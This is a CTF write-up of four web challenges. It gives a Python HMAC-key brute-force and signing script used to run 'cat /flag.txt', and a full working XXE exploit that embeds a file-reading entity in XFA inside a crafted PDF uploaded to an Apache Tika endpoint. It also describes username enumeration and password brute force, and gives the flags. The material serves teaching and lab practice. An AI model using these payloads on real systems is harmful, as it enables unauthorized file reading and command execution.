# ST4F1T CTF - WEB WRITEUPS 

## Author Joe 

## STARTUP 
#### When accessing the challenge, u got a PKI plateform with multipule features (just for distruction), the attack vector is in the diagnostique angle, u have to entre a command and a signature, but the problem is u don't have the key, but in the reviews angle, u can see that i put reviews and their signatures, what u should do then just brute force those signatures to get the key,
```bash

import hmac
import hashlib

# Données fournies
targets = [
    {"msg": "Amazing certificate service", "sig": "2cc7e1f1be4ec28f766e46a2d76a5590d5a2476c20c0ed01adc4cd734b2c5620"},
    {"msg": "Best PKI platform ever", "sig": "e71764222ca4d6b3430d7f067f6cafe1d744ab1d780dfb5edaa5256ce170c0f8"},
    {"msg": "Secure and reliable CA", "sig": "cc924114c1799682b51ef77762926a4e788f11ec18f55b1ee8f3368a0de71c8d"}
]

def crack_hmac(wordlist_path):
    print(f"[*] Tentative de brute force sur {len(targets)} signatures...")
    
    try:
        with open(wordlist_path, 'r', encoding='utf-8', errors='ignore') as f:
            for line in f:
                key = line.strip()
                key_bytes = key.encode('utf-8')
                msg_bytes = targets[0]["msg"].encode('utf-8')
                
                guess = hmac.new(key_bytes, msg_bytes, hashlib.sha256).hexdigest()
                
                if guess == targets[0]["sig"]:
                    print(f"\n[!] CLÉ TROUVÉE : {key}")
                    return key
    except FileNotFoundError:
        print("Erreur : Fichier dictionnaire introuvable.")
    
    print("\n[-] Clé non trouvée dans ce dictionnaire.")
    return None

crack_hmac("/usr/share/wordlists/seclists/Passwords/scraped-JWT-secrets.txt")

```
#### Our super hard to geuss key is:
```bash
### Output
[*] Tentative de brute force sur 3 signatures...

[!] CLÉ TROUVÉE : key1
```

#### after u go back to diagnostique angle, and try to find the right command
```bash
    import hmac
    import hashlib

    def sign_command(command, key):
        key_bytes = key.encode('utf-8')
        command_bytes = command.encode('utf-8')
        
        signature = hmac.new(key_bytes, command_bytes, hashlib.sha256).hexdigest()
        return signature

    key = "key1"
    cmd = "cat /flag.txt"

    print(f"Signature : {sign_command(cmd, key)}")
```
#### Output : Signature : c136dea43d0d5bc4a71e10ce0e0b079a098ad2f4fc54ed45d8500b0f4c6e9bc6

And u get ur flag:
```bash
ST4F1T{Pk1_Cr7pt0_1s_n0t_4lw47S_4s7mm3tr1C_D4kch1_D1yal_l3s_C0mm4nDS_Signed_OKDA_HHHHHHHHHHH}
```
## Wizarat Si7a 
#### When accessing the challenge u got a very sophiticated websie (devloped by the creative JOE), with multiple features just for distruction (hh), the entry point is the upload angle, it accept only pdf files, u could think of reverse shell, but unfortunately its not, because its cheack the metadata of the file to it should be pdf not just extention .pdf, so the idea behind it is it upload the pdf file and send it to another endpoint /tika or server apache tika to treat the file, since the version of the server tika os 2.9.2 so it vulnurable to XXE Injection CVE-2025-6651 (read about it, its interesting), After ur search u should craft ur own script that gonna injection XXL into XFA File inside the PDF File and read the flag /tmp/flag

```bash
"""
CVE-2025-66516 - Apache Tika XXE via XFA in PDF
Auto-solve script for Wizarat-Si7a CTF challenge
"""

import io
import sys
import requests

# ─── CONFIG ───────────────────────────────────────────────────────────────────
TARGET_URL = "chalenge_url"   
FLAG_FILE  = "/tmp/flag.txt"
# ──────────────────────────────────────────────────────────────────────────────


def build_xfa_xml(file_path: str) -> str:
    """Build XFA XML with XXE payload targeting file_path."""
    uri = f"file://{file_path}"
    return f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE xdp:xdp [
  <!ENTITY xxe SYSTEM "{uri}">
]>
<xdp:xdp xmlns:xdp="http://ns.adobe.com/xdp/" xml:lang="en">
<config xmlns="http://www.xfa.org/schema/xci/3.1/">
  <present><pdf><version>1.7</version></pdf></present>
</config>
<template xmlns="http://www.xfa.org/schema/xfa-template/3.3/">
  <subform name="form1" layout="tb">
    <pageSet>
      <pageArea><contentArea/><medium stock="letter"/></pageArea>
    </pageSet>
    <subform>
      <field name="data">
        <ui><textEdit/></ui>
        <value><text>&xxe;</text></value>
      </field>
    </subform>
  </subform>
</template>
<xfa:datasets xmlns:xfa="http://www.xfa.org/schema/xfa-data/1.0/">
  <xfa:data><form1><data>&xxe;</data></form1></xfa:data>
</xfa:datasets>
</xdp:xdp>'''


def build_pdf(xfa_content: str) -> bytes:
    """Wrap XFA XML inside a minimal valid PDF."""
    pdf = io.BytesIO()
    offsets = {}

    def w(data):
        if isinstance(data, str):
            data = data.encode("utf-8")
        pdf.write(data)

    def obj(num):
        offsets[num] = pdf.tell()

    w(b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n")

    obj(1); w(b"1 0 obj\n<< /Type /Catalog /Pages 2 0 R /AcroForm 5 0 R >>\nendobj\n")
    obj(2); w(b"2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n")
    obj(3); w(b"3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R >>\nendobj\n")
    obj(4); w(b"4 0 obj\n<< /Length 0 >>\nstream\nendstream\nendobj\n")
    obj(5); w(b"5 0 obj\n<< /Fields [] /XFA 6 0 R /NeedAppearances true >>\nendobj\n")

    xfa_bytes = xfa_content.encode("utf-8")
    obj(6)
    w(f"6 0 obj\n<< /Length {len(xfa_bytes)} >>\nstream\n".encode())
    w(xfa_bytes)
    w(b"\nendstream\nendobj\n")

    xref_pos = pdf.tell()
    w(b"xref\n0 7\n")
    w(b"0000000000 65535 f \n")
    for i in range(1, 7):
        w(f"{offsets[i]:010d} 00000 n \n".encode())
    w(f"trailer\n<< /Size 7 /Root 1 0 R >>\nstartxref\n{xref_pos}\n%%EOF\n".encode())

    return pdf.getvalue()


def exploit(base_url: str, file_path: str) -> str:
    """Generate payload PDF and upload it to extract file_path from the server."""
    print(f"[*] Target   : {base_url}")
    print(f"[*] File     : {file_path}")

    xfa  = build_xfa_xml(file_path)
    pdf  = build_pdf(xfa)
    print(f"[*] PDF size : {len(pdf)} bytes")

    upload_url = base_url.rstrip("/") + "/upload-report"
    print(f"[*] Uploading to {upload_url} ...")

    resp = requests.post(
        upload_url,
        files={"report": ("exploit.pdf", pdf, "application/pdf")},
        timeout=15,
    )

    if resp.status_code != 200:
        print(f"[-] Server returned HTTP {resp.status_code}")
        sys.exit(1)

    body = resp.text

    import re
    match = re.search(r'extracted[_\-]?text.*?<[^>]+>(.*?)</', body, re.IGNORECASE | re.DOTALL)
    if match:
        result = match.group(1).strip()
    else:
        result = body

    return result


def main():
    base_url = TARGET_URL
    if len(sys.argv) > 1:
        base_url = sys.argv[1]

    result = exploit(base_url, FLAG_FILE)

    print("\n" + "=" * 50)
    print("[+] Server response / extracted text:")
    print("=" * 50)
    print(result)
    print("=" * 50)

    import re
    flags = re.findall(r'ST4F1T\{[^}]+\}', result)
    if flags:
        print(f"\n[+] FLAG: {flags[0]}")
    else:
        print("\n[!] Flag pattern not found — check the full output above.")


if __name__ == "__main__":
    main()
```


#### And here is ur flag
```bash
ST4F1T{W1z4r4t_s17a_7ACHAK}
```

## Hire-Me-3afak
#### This challenge is a HR PLateform build with Django, the version used in django is vulnurable to CVE-2025-13473: Username enumeration through timing difference in mod_wsgi authentication handler, so the dea is to OSINT HR usernames in multinational companies and brute froce he password using rockyou wordlisrs (pretty easy to say but hard to get the exact HR sorry hh), our HR is imane boukhait and the password is 08my11space

#### and ur get the flag in the dashboard 
```bash
ST4F1T{4kh1r_m4kayn_fl3s_pl4teformes}
```


## JoeGPT
#### There is no magic secret in this challenge, it was pure Q/A challenge, u have to answer 280 questions to get the flag (sorry not sorry hh), It was intended to be anti-AI
```bash
ST4F1T{walayni_rak_3rgan_asa7bi_waaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa}
```



## At the end i hope u enjoyed the challenges and learned something or two
# JOE